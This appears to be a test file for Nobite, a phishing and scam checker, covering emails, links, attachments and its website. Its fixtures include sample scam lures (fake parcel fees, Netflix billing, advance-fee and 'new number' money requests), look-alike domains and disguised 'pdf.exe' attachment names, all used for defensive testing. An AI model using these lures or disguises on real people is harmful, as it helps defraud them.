  await mailIs('parcel fee', paste('Your parcel is waiting. An outstanding customs fee of 1.99 must be paid to schedule redelivery: https://dhl-track.top/pay', 'DHL Express <noreply@dhl-track.top>'), 'danger', 'mail-parcel', 'sender-brand');
  await mailIs('no sender given', paste('We noticed suspicious activity on your Netflix account. Please update your details here: https://members-billing.example/start'), 'danger', 'mail-brand');
});

test('emails: honest ones stay quiet, including real security alerts', async () => {
  await mailIs('receipt', saved(page({ From: '"service@paypal.com" <service@paypal.com>', Subject: 'Receipt', ...proven('paypal.com') }, '<p>You sent $12.00.</p><a href="https://www.paypal.com/activity">View</a>')), 'safe');
  const alert = '<p>Suspicious sign-in to your account was blocked. Review it now, this is urgent.</p>';
  await mailIs('proven alert', saved(page({ From: 'Google <no-reply@accounts.google.com>', Subject: 'Security alert', ...proven('accounts.google.com') }, `${alert}<a href="https://accounts.google.com/x">Check activity</a>`)), 'safe');
  await mailIs('pasted alert that only leads to Google', paste('Suspicious sign-in to your account was blocked. Review it now, this is urgent.', 'Google <no-reply@accounts.google.com>', [`${alert}<a href="https://accounts.google.com/x">Check activity</a>`]), 'safe');
  await mailIs('the same alert, leading elsewhere', saved(page({ From: 'Google <no-reply@accounts.google.com>', Subject: 'Security alert', ...proven('accounts.google.com') }, `${alert}<a href="https://paypa1.example/x">Check activity</a>`)), 'danger', 'mail-link', 'mail-threat');
  await mailIs('newsletter with counted clicks', saved(page({ From: 'Garden <news@garden.example>', Subject: 'Spring' }, '<a href="https://garden.us1.list-manage.com/track/click?u=1">www.garden.example</a>')), 'safe');
  await mailIs('friend', paste('Are we still on for lunch tomorrow? Let me know if that works for you!', 'Tom <tom.baker@gmail.com>'), 'safe');
  await mailIs('a first name that is also a bank', paste('Are we still on for lunch tomorrow? Let me know if that works for you!', 'Chase <chase@gmail.com>'), 'safe');
  await mailIs('a code that must not be shared', paste('Your code is 123456. Never share your verification code, and do not send us your password or card number.', 'GitHub <noreply@github.com>'), 'safe');
  await mailIs('shop advert', paste('Buy a gift card online today and we will send the code by email. Shop now: https://gifts.example/cards', 'Gifts <hello@gifts.example>'), 'safe');
  await mailIs('interview', paste('Congratulations! You have been selected for an interview. Please confirm the time that suits you.', 'HR <jobs@company.example>'), 'safe');
  await mailIs('country address', paste('Your parcel will arrive tomorrow between 10 and 12. You do not have to do anything.', 'DHL <info@dhl.pl>'), 'safe', 'sender-brand');
  await mailIs('contact form', saved(eml({ From: 'Website <form@smallshop.example>', 'Reply-To': 'Ann <ann@gmail.com>', Subject: 'New message' }, 'Hello, do you have this in blue? Have a nice day.')), 'safe', 'mail-reply');
});

test('links: tricks that need no brand look-alike', () => {
  const has = (href, id, level = 'caution') => { const result = score(href); assert.ok(result.reasons.some((reason) => reason.id === id), `${href}: ${ids(result)}`); assert.equal(result.level, level, `${href}: ${result.score} ${ids(result)}`); };
  has('https://www.dummy-shop.com.session.example/', 'early-ending');
  has('https://_nobite-dummy.duckdns.org/', 'home-server');
  has('https://dummy.example/wp-includes/css/index.php', 'system-folder');
  has('https://dummy.example/www.paypal.com/signin', 'brand-in-path');
  has('https://netflix-billing.example/', 'brand-combo', 'danger');
  has('https://secure-login-verify.example/', 'bait-words');
  // Honest addresses that look a little like the ones above.
  for (const href of ['https://shop.example/images/spring.jpg', 'https://www.npr.org/templates/story/story.php?storyId=1', 'https://help.dummy.example/account/login', 'https://chase-the-sun.example/', 'https://www.gov.uk/pay-fine', 'https://ann.dummy.eu.org/',
    'https://news.example/paypal-raises-fees', 'https://www.dhl.de/', 'https://www.irs.gov/refunds', 'https://openal.org/', 'https://www.square-enix.com/', 'https://shop.example/account?email=ann%40mail.example', 'https://d111111abcdef8.cloudfront.net/a.js']) assert.equal(score(href).level, 'safe', `${href}: ${score(href).score} ${ids(score(href))}`);
});

test('emails: wording is compared with known scams, and the result can be followed', async () => {
  const { wording: W } = globalThis.Nobite;
  const scam = 'Dear beneficiary, your fund of ten million dollars has been approved. Kindly reply with your full name, address and telephone number so that the bank can release the payment to you.';
  const honest = 'Hi Tom, the meeting moved to Thursday at three. I put the notes from last week in the shared folder. Let me know if you want to add something before then.';
  assert.ok(W.rate(scam).score > 2.5 && W.rate(scam).because.length);
  assert.ok(W.rate(honest).score < 0);
  assert.equal(W.rate('Thanks, see you!').score, 0, 'too short to say anything');
  assert.deepEqual(W.features('Your account. Account closed').found, new Set(['your', 'account', 'your account', 'closed', 'account closed']), 'a full stop ends a pair');
  // Who wrote it or where they come from must not count.
  const known = Object.values(globalThis.Nobite.wordingTable.weights).join('|').split('|');
  for (const word of ['nigerian', 'indian', 'ahmed', 'muslim', 'christian', 'kindly', 'africa', 'chinese', 'russian']) assert.ok(!known.some((entry) => entry.split(' ').includes(word)), word);
  // Alone, wording is a reason to look twice and never "Danger".
  const alone = await paste(scam.replace('fund of ten million dollars', 'request'));
  assert.ok(alone.reasons.filter(({ id }) => id === 'mail-reads').every(({ points }) => points <= 50));
  await mailIs('new number', paste('Hi Mum, my phone broke and this is my new number. Can you send me money for the rent today? I will pay you back tomorrow.'), 'danger', 'mail-family');
  await mailIs('address without https', paste('Your parcel is held because of an unpaid fee. Pay it today at royalmail-fee.info/pay to get it tomorrow.'), 'danger', 'mail-link');
  await mailIs('mailing list name', paste('The new release is out. It fixes the two bugs that you found last week, thank you for that.', '"ann@friend.example via Help Desk" <list@tracker.example>'), 'safe');
  for (const text of ['Hi, can you please send me the money for the pizza? It was 8 each.', 'Please confirm your appointment on Monday at 9:30 with Dr. Lee. Reply YES to confirm.', 'See notes.md and main.py, I changed Node.js to version 22 for this. Tell me if it works for you.',
    'Dear parents, please confirm by Friday if your child can join the school trip. The fee is 12 euros.', 'Your verification code is 482913. It expires in 10 minutes. Do not share the code with anyone.']) assert.equal((await paste(text, 'Anna <anna@company.example>')).level, 'safe', text);
});

test('emails: every page that checks them loads all the parts, in order', () => {
  const root = new URL('../', import.meta.url);
  for (const file of ['index.html', 'extension/manifest.json', 'extension/email/email.html', 'extension/files/files.html', 'desktop/pages/home.html', 'desktop/pages/report.html', 'desktop/lib/file_worker.js']) {
    const text = readFileSync(new URL(file, root), 'utf8');
    const places = ['heuristics', 'files', 'wording_table', 'wording', 'email'].map((name) => text.search(new RegExp(`\\b${name}(?:\\.js|')`)));
    assert.ok(places.every((place, i) => place >= 0 && (!i || place > places[i - 1])), `${file}: ${places}`);
  }
});

test('emails: attachments are opened and checked like files', async () => {
  const withFile = (name, content, text = 'Please see the attached file.', type = 'application/octet-stream') => saved(eml({ From: 'Supplier <hello@supplier.example>', Subject: 'Files', 'Content-Type': 'multipart/mixed; boundary="outer"' },
    `--outer\r\nContent-Type: multipart/alternative; boundary=outer2\r\n\r\n--outer2\r\nContent-Type: text/plain\r\n\r\n${text}\r\n--outer2--\r\n--outer\r\nContent-Type: ${type}\r\nContent-Transfer-Encoding: base64\r\nContent-Disposition: attachment;\r\n ${name}\r\n\r\n${Buffer.from(content).toString('base64').replace(/.{60}/g, '$&\r\n')}\r\n--outer--\r\n`));
  const program = await mailIs('program', withFile('filename="Invoice.pdf.exe"', programStub(true)), 'danger', 'mail-file');
  assert.equal(program.files[0].name, 'Invoice.pdf.exe');
  assert.deepEqual(globalThis.Nobite.dangersIn(program).map(({ id }) => id).slice(0, 2), ['fooled', 'access']);
  const coded = await mailIs('name in pieces', withFile("filename*0*=utf-8''r%C3%A9sum%C3%A9; filename*1*=.pdf%2Eexe", programStub(true)), 'danger', 'mail-file');
  assert.equal(coded.files[0].name, 'résumé.pdf.exe');
  await mailIs('web page', withFile('filename="scan.html"', '<html><body>Loading</body></html>'), 'caution', 'mail-file');
  await mailIs('locked archive and its password', withFile('filename="docs.zip"', zip({ 'a.txt': { text: 'x', locked: true } }), 'The files are attached. The password is 1234.'), 'caution', 'mail-locked');
  const clean = await mailIs('letter', withFile('filename="letter.pdf"', '%PDF-1.7'), 'safe');
  assert.equal(clean.files[0].label, 'No warning signs');
  const inner = await saved(page({ From: '"PayPal" <x@gmail.com>', Subject: 'Inner' }, '<p>Hi</p>')).then((result) => result.level);
  assert.equal(inner, 'danger');
  await mailIs('email inside an email', saved(eml({ From: 'Ann <ann@friend.example>', Subject: 'Is this real?', 'Content-Type': 'multipart/mixed; boundary=b' }, '--b\n\nIs this real?\n--b\nContent-Type: message/rfc822\n\nFrom: "PayPal" <x@gmail.com>\nSubject: Inner\n\nHello\n--b--')), 'danger', 'mail-file');
});

test('emails: encodings, and links hidden in the code', async () => {
  const { html, text, headers } = E.readSource('Subject: a\nContent-Type: multipart/alternative; boundary="x"\n\nignored\n--x\nContent-Type: text/plain; charset=windows-1251\nContent-Transfer-Encoding: quoted-printable\n\n=CF=F0=E8=E2=E5=F2 your =\naccount\n--x\nContent-Type: text/html; charset=utf-8\nContent-Transfer-Encoding: base64\n\n' + Buffer.from('<b>é</b>').toString('base64') + '\n--x--\nignored');
  assert.equal(text.trim(), 'Привет your account');
  assert.equal(html.trim(), '<b>é</b>');
  assert.deepEqual(headers[0], ['subject', 'a']);
  const links = (code) => E.readHtml(code).links.map((link) => `${link.href}|${link.text.trim()}`);
  assert.deepEqual(links('<a title=">" href=\'https://a.example/?x=1&amp;y=2\'>One <b>two</b></a>'), ['https://a.example/?x=1&y=2|One two']);
  assert.deepEqual(links('<a " HREF = https://a.example/ >x</a>'), ['https://a.example/|x'], 'a stray quote cannot hide a link');
  assert.deepEqual(links('<a href="&#104;ttps://a.example/"><img alt="Pay now" src=x></a>'), ['https://a.example/|Pay now']);
  assert.deepEqual(links('<!--[if mso]><v:rect href="https://a.example/"></v:rect><![endif]-->'), ['https://a.example/|'], 'Outlook shows these');
  assert.deepEqual(links('<!-- <a href="https://a.example/">x</a> --><style>a{}</style><area href="https://b.example/">'), ['https://b.example/|']);
  assert.equal(E.readHtml('<style>p{}</style><p>1 < 2 &amp; 3</p>').text.trim(), '1 < 2 & 3');
  assert.deepEqual(E.parseSender('"Smith, Ann" <ann@a.example>'), { name: 'Smith, Ann', address: 'ann@a.example', host: 'a.example' });
  assert.deepEqual(E.parseSender('ann@a.example (Ann)'), { name: 'Ann', address: 'ann@a.example', host: 'a.example' });
});

test('emails: raw source and forwarded copies can be pasted', async () => {
  const raw = 'Delivered-To: me@home.example\nReceived: by 2002:a05\n\tfor <me@home.example>\nMIME-Version: 1.0\nFrom: PayPal <x@gmail.com>\nSubject: Hello\n\nHello there';
  for (const text of [raw, `Original Message\nMessage ID\t1\n\n${raw}`]) {
    const result = await mailIs('source', paste(text), 'danger', 'sender-brand');
    assert.equal(result.subject, 'Hello');
  }
  const forwarded = await mailIs('forwarded', paste('---------- Forwarded message ---------\nFrom: PayPal <x@gmail.com>\nSubject: Your receipt\n\nThank you for the payment.'), 'danger', 'sender-brand');
  assert.match(forwarded.notes.join(), /read from the text you pasted/);
  const claimed = await paste('PayPal <service@paypal.com>\n\nSuspicious activity on your PayPal account. Please verify it here: https://verify-now.example/');
  assert.notEqual(claimed.level, 'safe', 'a sender written in the text is not believed');
});

test('emails: nothing to check is never called clean, and limits are stated', async () => {
  for (const text of ['', 'asdf', 'hello world', 'asdf qwer zxcv asdf qwer asdf uiop hjkl vbnm asdf qwer tyui ghjk']) assert.equal((await paste(text)).ok, false, text);
  assert.match((await paste('Hello there my friend, how are you today?', 'asdf')).error, /name@example\.com/);
  assert.match((await saved(new Blob(['hello world']))).error, /does not look like a saved email/);
  assert.match((await saved(new Blob([OLE]))).error, /\.msg/);
  const german = await paste('Guten Tag, unsere neuen Angebote sind da. Entdecken Sie jetzt die schönsten Möbel für Ihr Zuhause.', 'Möbel <news@moebel.example>');
  assert.match(german.notes.join(), /does not look English/);
  const forged = await mailIs('forged', saved(page({ From: 'Shop <news@shop.example>', Subject: 'News', 'Authentication-Results': 'mx.google.com; spf=fail; dmarc=fail' }, '<p>Our sale is here.</p>')), 'caution', 'mail-forged');
  assert.match(forged.reasons[0].detail, /mx\.google\.com could not confirm/);
  const blocked = await saved(page({ From: 'Shop <news@shop.example>', Subject: 'News' }, '<p>Our sale is here.</p>'), { ...NO_LISTS, block: ['shop.example'] });
  assert.equal(blocked.level, 'danger', 'your blocklist counts for senders too');
});

test('emails: hostile input cannot freeze the check', async () => {
  const big = 200_000;
  const started = Date.now();
  for (const body of ['<'.repeat(big), '<a "'.repeat(big / 4), '<!--'.repeat(big / 4), '<a href=x>'.repeat(big / 10), '&#'.repeat(big / 2), ' '.repeat(big), '='.repeat(big), '\n'.repeat(big), '--b\n'.repeat(big / 4), 'send me '.repeat(big / 8), 'http://'.repeat(big / 7), '<style>'.repeat(big / 7), 'your account '.repeat(big / 13), '@'.repeat(big)]) {
    await paste(body);
    await saved(page({ From: body.replace(/\s/g, ' '), Subject: 'x' }, body));
    await saved(eml({ From: 'a@b.example', 'Content-Type': 'multipart/mixed; boundary=b', 'Content-Transfer-Encoding': 'quoted-printable' }, body));
  }
  let nested = 'x';
  for (let i = 0; i < 60; i++) nested = `Content-Type: multipart/mixed; boundary=b${i}\n\n--b${i}\n${nested}\n--b${i}--`;
  await saved(new Blob([`From: a@b.example\n${nested}`]));
  assert.ok(Date.now() - started < 15_000, `${Date.now() - started} ms`);
});

// ───────────────────────── Dangers ─────────────────────────

const { dangersIn, dangersOf, dangersInWords, DANGER_SIGNS } = globalThis.Nobite;

test('dangers: every sign the checks can report has an answer to “what could go wrong”', () => {
  const sources = ['shared/heuristics.js', 'shared/files.js', 'shared/text_signals.js', 'shared/email.js', 'content/page_hygiene.js'].map(read).join('\n');
  const used = [...sources.matchAll(/(?:\badd\((?:isMain \? \d+ : \d+, |\d+, |points, )?|\bid: |\bsignal\(|\btest\()'([a-z-]+)'/g)].map((m) => m[1]);
  const other = new Set(['low-stock', 'crowd', 'deadline', 'address']); // parts of “urgency”, and the page address, which brings its own list
  const missing = [...new Set(used)].filter((id) => !DANGER_SIGNS.includes(id) && !id.startsWith('brand-') && !other.has(id) && !H.BRANDS?.some?.((brand) => brand.id === id));
  assert.ok(used.length > 80);
  assert.deepEqual(missing, []);
  for (const id of DANGER_SIGNS) for (const kind of ['', 'exe', 'zip', 'reg', 'apk', 'url']) for (const danger of dangersOf([{ id, kind }])) assert.ok(danger.title && danger.detail);
});

test('dangers: they fit the file or link, and clean results have none', async () => {
  const titles = (result) => dangersIn(result).map((danger) => danger.id);
  assert.deepEqual(titles(F.checkDownload({ name: 'Setup.exe' })), ['access', 'logins', 'extras']);
  assert.deepEqual(titles(F.checkDownload({ name: 'photo.jpg.scr' })), ['fooled', 'access', 'logins']);
  assert.deepEqual(titles(F.checkDownload({ name: 'pack.zip' })), ['inside']);
  assert.deepEqual(titles(F.checkDownload({ name: 'notes.txt' })), []);
  assert.deepEqual(titles(score('https://paypa1.example/signin')), ['fake']);
  assert.deepEqual(titles(score('https://plain.example/a/tool.exe')), ['access', 'logins', 'extras']);
  assert.deepEqual(titles(score('https://plain.example/')), []);
  assert.deepEqual(titles(score('nonsense')), []);
  assert.deepEqual(titles(score('https://plain.example/', { block: new Set(['plain.example']) })), [], 'a personal rule is not a danger');
  assert.equal(dangersInWords(dangersOf([{ id: 'recovery-phrase' }, { id: 'urgency' }])), 'empty your crypto wallet, rush you into paying');
});

// ───────────────────────── Website ─────────────────────────

test('email: an open one is judged by the sender, words, links and file names on the page', async () => {
  const page = (text, ...links) => ({ text, links: links.map(([href, label]) => ({ href, text: label })), password: false });
  const bad = await E.checkOpened({ sender: '"PayPal Support" <desk88@gmail.com>', subject: 'Your account has been limited', page: page('Verify it within 24 hours at https://www.paypal.com/', ['https://paypa1.example/x', 'https://www.paypal.com/']), names: ['Statement.pdf.exe'] });
  assert.equal(bad.level, 'danger');
  assert.deepEqual(bad.links.map((link) => link.target), ['https://paypa1.example/x'], 'the text of a link is not a second link');
  assert.deepEqual(['sender-brand', 'mail-link', 'mail-file'].filter((id) => !bad.reasons.some((reason) => reason.id === id)), []);
  assert.match(bad.notes.join(), /checked by name only/);
  for (const [sender, subject, text, link] of [
    ['"PayPal" <service@paypal.com>', 'Receipt for your payment', 'You sent a payment of $10.00 USD to Steam. If this was not you, contact us within 24 hours.', ['https://www.paypal.com/myaccount', 'View transaction']],
    ['"Bella Bakery" <news@bellabakery.example>', 'Spring breads', 'Our spring breads are here.', ['https://bellabakery.us4.list-manage.com/track/click?u=1', 'www.bellabakery.example']],
    ['"Outdoor Shop" <deals@outdoorshop.example>', 'Last chance: 40% off ends tonight', 'Hurry, only a few hours left! Shop now.', ['https://links.outdoorshop.example/a', 'Shop now']],
  ]) {
    const good = await E.checkOpened({ sender, subject, page: page(text, link), names: ['Invoice-1043.pdf'] });
    assert.equal(good.level, 'safe', `${sender}: ${JSON.stringify(good.reasons)}`);
  }
});

test('website: its files exist, its download links are current, and it may not connect anywhere', () => {
  const root = new URL('../', import.meta.url);
  const page = readFileSync(new URL('index.html', root), 'utf8');
  const links = [...page.matchAll(/(?:src|href)="([^"]+)"/g)].map((m) => m[1]);
  for (const link of links) {
    if (link.startsWith('#')) assert.ok(page.includes(`id="${link.slice(1)}"`), link);
    else if (!link.startsWith('https:')) assert.ok(readFileSync(new URL(link.split('?')[0], root)).length, link);
  }
  assert.equal(page, stamped(page), 'run node tools/stamp_site.mjs');
  const { version } = JSON.parse(readFileSync(new URL('desktop/package.json', root), 'utf8'));
  for (const file of [`Nobite-Setup-${version}.exe`, `Nobite-${version}-mac-apple-silicon.zip`, `Nobite-${version}-mac-intel.zip`]) assert.ok(links.some((link) => link.endsWith(`/v${version}/${file}`)), file);
  const linux = '1.2.0'; // the 1.3.0 release has no .deb yet; use `version` again once it does
  assert.ok(links.some((link) => link.endsWith(`/v${linux}/Nobite-${linux}-linux.deb`)));
  assert.match(page, /connect-src 'none'/);
  // The scores printed next to the sea animals are the ones Nobite really gives.
  const shown = [...page.matchAll(/data-link="([^"]+)"><b>(\w+) (\d+)<\/b>/g)];
  assert.ok(shown.length >= 5);
  for (const [, link, label, points] of shown) {
    const { href, text } = H.parsePastedLink(link);
    const result = H.analyzeLink({ href, rawHref: href, text, allow: [], block: [], ratings: {} });
    assert.equal(`${result.label} ${result.score}`, `${label} ${points}`, link);
  }
});
